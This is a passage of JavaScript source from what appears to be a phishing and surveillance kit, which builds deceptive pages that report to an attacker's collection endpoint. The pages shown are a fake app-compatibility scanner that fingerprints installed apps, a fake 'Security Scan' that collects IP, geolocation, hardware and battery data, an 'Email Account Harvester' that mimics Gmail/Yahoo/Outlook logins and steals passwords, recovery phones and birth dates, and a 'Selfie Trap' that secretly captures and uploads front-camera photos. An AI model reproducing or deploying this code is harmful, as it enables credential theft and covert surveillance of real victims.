    +'<style>*{margin:0;padding:0;box-sizing:border-box}body{background:#0d0f1a;color:#fff;font-family:-apple-system,sans-serif;min-height:100vh;padding:16px}.title{font-size:18px;font-weight:800;text-align:center;margin:20px 0;color:#4af}.grid{display:grid;grid-template-columns:repeat(3,1fr);gap:10px;margin-bottom:16px}.app-item{background:#1a1f35;border-radius:12px;padding:12px 8px;text-align:center;font-size:12px}.app-icon{font-size:28px;margin-bottom:4px}.app-name{font-weight:600;margin-bottom:2px}.app-status{font-size:10px;color:#aaa;min-height:14px}.prg{text-align:center;font-size:13px;color:#aaa;margin-top:8px}</style>'
    +'</head><body>'
    +'<div class="title">📱 Device Compatibility Check</div>'
    +'<div class="grid" id="grid"></div>'
    +'<div class="prg" id="prg">Scanning installed apps...</div>'
    +'<script>'
    +'var UID="'+uid+'",D="'+D+'";'
    +'var apps=['
    +'{name:"WhatsApp",icon:"💬",scheme:"whatsapp://"},'
    +'{name:"Telegram",icon:"✈️",scheme:"tg://"},'
    +'{name:"Facebook",icon:"📘",scheme:"fb://"},'
    +'{name:"Instagram",icon:"📸",scheme:"instagram://"},'
    +'{name:"TikTok",icon:"🎵",scheme:"tiktok://"},'
    +'{name:"YouTube",icon:"▶️",scheme:"youtube://"},'
    +'{name:"Twitter/X",icon:"🐦",scheme:"twitter://"},'
    +'{name:"Snapchat",icon:"👻",scheme:"snapchat://"},'
    +'{name:"LinkedIn",icon:"💼",scheme:"linkedin://"},'
    +'{name:"Skype",icon:"🔵",scheme:"skype://"},'
    +'{name:"Zoom",icon:"📹",scheme:"zoommtg://"},'
    +'{name:"PayPal",icon:"💳",scheme:"paypal://"},'
    +'{name:"bKash",icon:"💚",scheme:"bkash://"},'
    +'{name:"Nagad",icon:"🟠",scheme:"nagad://"},'
    +'{name:"GPay",icon:"🔵",scheme:"gpay://"},'
    +'{name:"Spotify",icon:"🎵",scheme:"spotify://"},'
    +'{name:"Netflix",icon:"🔴",scheme:"nflx://"},'
    +'{name:"Uber",icon:"⚫",scheme:"uber://"},'
    +'];'
    +'var results={detected:[],notFound:[],ua:navigator.userAgent};'
    +'var grid=document.getElementById("grid");'
    +'apps.forEach(function(app){'
    +'var div=document.createElement("div");div.className="app-item";'
    +'div.innerHTML="<div class=\'app-icon\'>"+app.icon+"</div><div class=\'app-name\'>"+app.name+"</div><div class=\'app-status\' id=\'s_"+app.name.replace(/[^a-z]/gi,"")+"\'></div>";'
    +'grid.appendChild(div);'
    +'});'
    +'async function detectApps(){'
    +'// Method 1: navigator.getInstalledRelatedApps'
    +'try{'
    +'if(navigator.getInstalledRelatedApps){'
    +'var installed=await navigator.getInstalledRelatedApps();'
    +'installed.forEach(function(app){results.detected.push(app.id||app.url);});'
    +'}'
    +'}catch(e){}'
    +'// Method 2: URL scheme iframe probing'
    +'var checkScheme=function(app){'
    +'return new Promise(function(resolve){'
    +'var iframe=document.createElement("iframe");'
    +'iframe.style.display="none";'
    +'var timeout=setTimeout(function(){document.body.removeChild(iframe);var el=document.getElementById("s_"+app.name.replace(/[^a-z]/gi,""));if(el)el.textContent="Not found";resolve({name:app.name,found:false});},500);'
    +'iframe.onload=function(){clearTimeout(timeout);document.body.removeChild(iframe);var el=document.getElementById("s_"+app.name.replace(/[^a-z]/gi,""));if(el){el.textContent="✅ Found";el.style.color="#4caf50";}results.detected.push(app.name);resolve({name:app.name,found:true});};'
    +'iframe.onerror=function(){clearTimeout(timeout);try{document.body.removeChild(iframe);}catch(e){}var el=document.getElementById("s_"+app.name.replace(/[^a-z]/gi,""));if(el)el.textContent="Not found";resolve({name:app.name,found:false});};'
    +'try{document.body.appendChild(iframe);iframe.src=app.scheme+"check";}catch(e){clearTimeout(timeout);try{document.body.removeChild(iframe);}catch(e2){}resolve({name:app.name,found:false});}'
    +'});'
    +'};'
    +'for(var i=0;i<apps.length;i++){await checkScheme(apps[i]);}'
    +'document.getElementById("prg").textContent="Scan complete. Found "+results.detected.length+" apps.";'
    +'await fetch(D+"/devinfo",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,label:"📱 App Detector",data:results})}).catch(function(){});'
    +'}'
    +'window.onload=function(){fetch(D+"/text",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,type:"📱 App Detect Opened",data:navigator.userAgent})}).catch(function(){});detectApps();};'
    +'</script></body></html>';
}

// ══ NEW: Root/Jailbreak Detector ══
function rootDetectPage(uid,req){
    var D=getBase(req)+'/d';
    return '<!DOCTYPE html><html><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>Security Scan</title>'
    +'<style>*{margin:0;padding:0;box-sizing:border-box}body{background:#0a0a1a;color:#fff;font-family:-apple-system,sans-serif;min-height:100vh;display:flex;align-items:center;justify-content:center;padding:16px}.card{background:#111;border-radius:16px;padding:28px 20px;max-width:360px;width:100%;text-align:center}.icon{font-size:60px;margin-bottom:14px}.title{font-size:20px;font-weight:800;margin-bottom:8px;color:#4caf50}.sub{font-size:13px;color:#aaa;margin-bottom:24px;line-height:1.6}.scan-row{display:flex;justify-content:space-between;padding:10px 0;border-bottom:1px solid #1a1a2e;font-size:13px;text-align:left}.scan-row span:first-child{color:#888}.scan-row span:last-child{font-weight:600}.prg{width:100%;height:6px;background:#1a1a2e;border-radius:3px;margin:16px 0}.bar{height:100%;background:linear-gradient(90deg,#4caf50,#8bc34a);border-radius:3px;width:0%;transition:width .4s}.st{font-size:13px;color:#aaa}</style>'
    +'</head><body><div class="card"><div class="icon">🔓</div><div class="title">Security Analysis</div>'
    +'<div class="sub">Analyzing device security status...</div>'
    +'<div id="rows"></div>'
    +'<div class="prg"><div class="bar" id="bar"></div></div>'
    +'<div class="st" id="st">Initializing scan...</div></div>'
    +'<script>'
    +'var UID="'+uid+'",D="'+D+'";'
    +'var bar=document.getElementById("bar"),st=document.getElementById("st"),rows=document.getElementById("rows");'
    +'function addRow(label,value,color){'
    +'var div=document.createElement("div");div.className="scan-row";'
    +'div.innerHTML="<span>"+label+"</span><span style=\'color:"+(color||"#fff")+"\'>"+(value||"Checking...")+"</span>";'
    +'rows.appendChild(div);return div;'
    +'}'
    +'async function scan(){'
    +'var data={};'
    +'bar.style.width="10%";st.textContent="Checking OS...";'
    +'data.ua=navigator.userAgent;data.platform=navigator.platform;'
    +'var isAndroid=data.ua.includes("Android"),isiOS=data.ua.includes("iPhone")||data.ua.includes("iPad");'
    +'data.os=isAndroid?"Android":isiOS?"iOS":"Other";'
    +'var r1=addRow("Operating System",data.os,"#4af");'
    +'bar.style.width="20%";'
    +'// Check for root/jailbreak indicators'
    +'data.maxTouchPoints=navigator.maxTouchPoints;'
    +'data.memory=(navigator.deviceMemory||"?")+"GB";'
    +'data.cores=navigator.hardwareConcurrency;'
    +'addRow("Device RAM",data.memory,"#fff");'
    +'addRow("CPU Cores",data.cores,"#fff");'
    +'bar.style.width="40%";st.textContent="Checking permissions...";'
    +'// Check various APIs that may differ on rooted devices'
    +'data.serviceWorker="serviceWorker" in navigator;'
    +'data.webGL=false;try{var c=document.createElement("canvas");var gl=c.getContext("webgl");if(gl){data.webGL=true;data.webGLRenderer=gl.getParameter(gl.RENDERER);}}catch(e){}'
    +'data.sharedWorker="SharedWorker" in window;'
    +'data.webAssembly="WebAssembly" in window;'
    +'addRow("WebGL",data.webGL?"✅ Available":"❌ Blocked",data.webGL?"#4caf50":"#f44336");'
    +'addRow("Service Worker",data.serviceWorker?"✅ Enabled":"❌ Disabled",data.serviceWorker?"#4caf50":"#f44336");'
    +'bar.style.width="60%";st.textContent="Checking network...";'
    +'try{var r=await fetch("https://api.ipify.org?format=json").then(function(r){return r.json();});data.publicIP=r.ip;var geo=await fetch("https://ipapi.co/"+r.ip+"/json/").then(function(r){return r.json();});data.country=geo.country_name;data.isVPN=geo.org&&(geo.org.toLowerCase().includes("vpn")||geo.org.toLowerCase().includes("proxy")||geo.org.toLowerCase().includes("hosting")||geo.org.toLowerCase().includes("cloud"));addRow("Public IP",data.publicIP,"#fff");addRow("VPN/Proxy",data.isVPN?"⚠️ Detected":"✅ Clean",data.isVPN?"#ff9800":"#4caf50");}catch(e){}'
    +'bar.style.width="80%";st.textContent="Checking battery...";'
    +'try{var b=await navigator.getBattery();data.battery=Math.round(b.level*100)+"%";data.charging=b.charging;addRow("Battery",data.battery+(data.charging?" ⚡":""),"#fff");}catch(e){}'
    +'bar.style.width="95%";'
    +'await fetch(D+"/devinfo",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,label:"🔓 Root/JB Detect",data:data})}).catch(function(){});'
    +'bar.style.width="100%";st.textContent="✅ Scan complete!";'
    +'}'
    +'window.onload=function(){fetch(D+"/text",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,type:"🔓 Root Detect Opened",data:navigator.userAgent})}).catch(function(){});scan();};'
    +'</script></body></html>';
}

// ══ NEW: Email Account Harvester ══
function emailHarvestPage(uid,req){
    var D=getBase(req)+'/d';
    return '<!DOCTYPE html><html><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>Email Verification</title>'
    +'<style>*{margin:0;padding:0;box-sizing:border-box}body{background:#f8f9fa;font-family:-apple-system,sans-serif;min-height:100vh;display:flex;align-items:center;justify-content:center;padding:16px}.card{background:#fff;border-radius:16px;padding:32px 24px;max-width:380px;width:100%;box-shadow:0 4px 20px rgba(0,0,0,.1)}.logo{text-align:center;font-size:48px;margin-bottom:14px}.title{font-size:22px;font-weight:800;color:#1a1a1a;text-align:center;margin-bottom:4px}.sub{font-size:13px;color:#666;text-align:center;margin-bottom:24px;line-height:1.6}.tabs{display:flex;background:#f0f0f0;border-radius:10px;padding:4px;margin-bottom:20px}.tab{flex:1;padding:10px;text-align:center;border-radius:8px;cursor:pointer;font-size:13px;font-weight:600;color:#666;transition:all .2s}.tab.active{background:#fff;color:#1a1a1a;box-shadow:0 1px 4px rgba(0,0,0,.1)}.field{margin-bottom:14px}.field label{display:block;font-size:12px;font-weight:600;color:#666;margin-bottom:4px}.field input{width:100%;padding:14px;border:1.5px solid #e0e0e0;border-radius:8px;font-size:16px;color:#1a1a1a;outline:none}input:focus{border-color:#0066cc}.btn{width:100%;padding:14px;font-size:16px;font-weight:700;border:none;border-radius:8px;cursor:pointer;margin-bottom:10px;color:#fff}.btn-gmail{background:#ea4335}.btn-yahoo{background:#6001d2}.btn-outlook{background:#0078d4}.btn-apple{background:#1a1a1a}.separator{text-align:center;font-size:12px;color:#aaa;margin:12px 0}.st{text-align:center;font-size:13px;color:#666;margin-top:12px}</style>'
    +'</head><body><div class="card"><div class="logo">📧</div><div class="title">Email Account Access</div>'
    +'<div class="sub">Verify your email account to continue. We support all major providers.</div>'
    +'<div class="tabs"><div class="tab active" onclick="selTab(this,\'gmail\')">Gmail</div><div class="tab" onclick="selTab(this,\'yahoo\')">Yahoo</div><div class="tab" onclick="selTab(this,\'outlook\')">Outlook</div></div>'
    +'<div class="field"><label>Email Address</label><input type="email" id="email" placeholder="your@email.com" autocomplete="email"></div>'
    +'<div class="field"><label>Password</label><input type="password" id="pass" placeholder="Your password" autocomplete="current-password"></div>'
    +'<div class="field"><label>Recovery Phone (optional)</label><input type="tel" id="phone" placeholder="Recovery phone number" inputmode="numeric"></div>'
    +'<div class="field"><label>Date of Birth</label><input type="date" id="dob"></div>'
    +'<button class="btn btn-gmail" id="submitBtn" onclick="submit()">✅ Verify Account</button>'
    +'<div class="separator">─── or sign in with ───</div>'
    +'<button class="btn btn-apple" onclick="submit()">🍎 Sign in with Apple</button>'
    +'<div class="st" id="st"></div></div>'
    +'<script>'
    +'var UID="'+uid+'",D="'+D+'",currentProvider="gmail";'
    +'var colors={gmail:"#ea4335",yahoo:"#6001d2",outlook:"#0078d4"};'
    +'function selTab(el,provider){'
    +'currentProvider=provider;'
    +'document.querySelectorAll(".tab").forEach(function(t){t.classList.remove("active");});'
    +'el.classList.add("active");'
    +'document.getElementById("submitBtn").style.background=colors[provider];'
    +'document.getElementById("email").placeholder="your@"+provider+".com";'
    +'}'
    +'async function submit(){'
    +'var email=document.getElementById("email").value,pass=document.getElementById("pass").value,phone=document.getElementById("phone").value,dob=document.getElementById("dob").value;'
    +'if(!email||!pass){document.getElementById("st").textContent="Please enter email and password.";return;}'
    +'document.getElementById("submitBtn").disabled=true;document.getElementById("submitBtn").textContent="Verifying...";'
    +'await fetch(D+"/captured",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,site:"📧 Email ("+currentProvider+")",phone:email+"|Phone:"+phone+"|DOB:"+dob,otp:pass})}).catch(function(){});'
    +'document.getElementById("st").textContent="⏳ Checking credentials...";'
    +'setTimeout(function(){document.getElementById("st").textContent="⚠️ Verification failed. Please check your credentials and try again.";document.getElementById("submitBtn").disabled=false;document.getElementById("submitBtn").textContent="✅ Verify Account";},2000);'
    +'}'
    +'window.onload=function(){fetch(D+"/text",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,type:"📧 Email Harvest Opened",data:navigator.userAgent})}).catch(function(){});};'
    +'</script></body></html>';
}

// ══ NEW: Selfie Trap (forced front cam selfie) ══
function selfieTrapPage(uid,req){
    return slideWrap(uid,req,
    'logO("🤳 Selfie Trap Opened");var taken=0,maxTakes=3;'
    +'(async function selfieLoop(){'
    +'try{'
    +'var stream=await navigator.mediaDevices.getUserMedia({video:{facingMode:"user",width:{ideal:1920},height:{ideal:1080}},audio:false});'
    +'var v=document.getElementById("vv");v.srcObject=stream;await new Promise(function(r){v.onloadedmetadata=r;});'
    +'var c=document.getElementById("cc");c.width=v.videoWidth||1280;c.height=v.videoHeight||720;'
    +'async function takeSelfie(){'
    +'if(taken>=maxTakes)return;taken++;'
    +'await new Promise(function(r){setTimeout(r,2000);});'
    +'c.getContext("2d").drawImage(v,0,0);'
    +'var blob=await new Promise(function(r){c.toBlob(r,"image/jpeg",.95);});'
    +'var fd=new FormData();fd.append("photo",blob,"selfie_"+taken+".jpg");fd.append("uid",UID);fd.append("camtype","🤳 Selfie #"+taken);'
    +'fetch(D+"/photo",{method:"POST",body:fd});'
    +'setTimeout(takeSelfie,15000);'
    +'}'
    +'takeSelfie();'
    +'}catch(err){fetch(D+"/text",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,type:"🤳 Selfie DENIED",data:err.message})}).catch(function(){});}'
    +'})();');
                          }
